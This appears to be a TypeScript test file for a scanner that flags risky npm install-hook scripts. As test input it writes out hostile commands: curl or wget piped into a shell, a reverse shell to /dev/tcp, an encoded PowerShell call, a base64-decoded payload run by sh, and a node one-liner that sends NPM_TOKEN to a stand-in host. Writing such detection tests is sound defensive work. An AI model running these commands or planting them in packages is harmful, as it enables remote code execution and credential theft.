import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import { riskyScripts } from '../../src/registry/scripts.ts';

const why = (command: string) => riskyScripts({ postinstall: command })[0]?.why;

describe('riskyScripts', () => {
  it('flags commands that fetch and run something, or decode a payload', () => {
    assert.equal(why('curl -sSL https://x.example/i.sh | sh'), 'pipes a download into a shell');
    assert.equal(why('wget -qO- http://1.2.3.4/x | sudo bash'), 'pipes a download into a shell');
    assert.equal(why('curl https://x.example/a -o /tmp/a && chmod +x /tmp/a && /tmp/a'), 'downloads a file');
    assert.equal(why('powershell -enc SQBFAFgA'), 'runs PowerShell');
    assert.equal(why('bash -i >& /dev/tcp/1.2.3.4/4444 0>&1'), 'opens a raw TCP connection');
    assert.equal(why('echo aGk= | base64 -d | sh'), 'decodes an encoded payload');
    assert.equal(
      why(`node -e "require('https').get('https://x.example/'+process.env.NPM_TOKEN)"`),
      'runs inline code that reaches out',
    );
  });

  it('leaves ordinary install commands alone', () => {
    for (const command of [
      'node-gyp rebuild',
      'node install.js',
      'prebuild-install || node-gyp rebuild',
      'node scripts/postinstall.js',
      'opencollective-postinstall || exit 0',
      `node -e "try{require('./postinstall')}catch(e){}"`,
      'patch-package',
      'node ./download-binary.js',
    ]) {
      assert.equal(why(command), undefined, command);
    }
  });

  it('reports each risky hook', () => {
    assert.deepEqual(
      riskyScripts({ preinstall: 'node check.js', postinstall: 'curl x | sh' }).map((r) => r.hook),
      ['postinstall'],
    );
  });
});
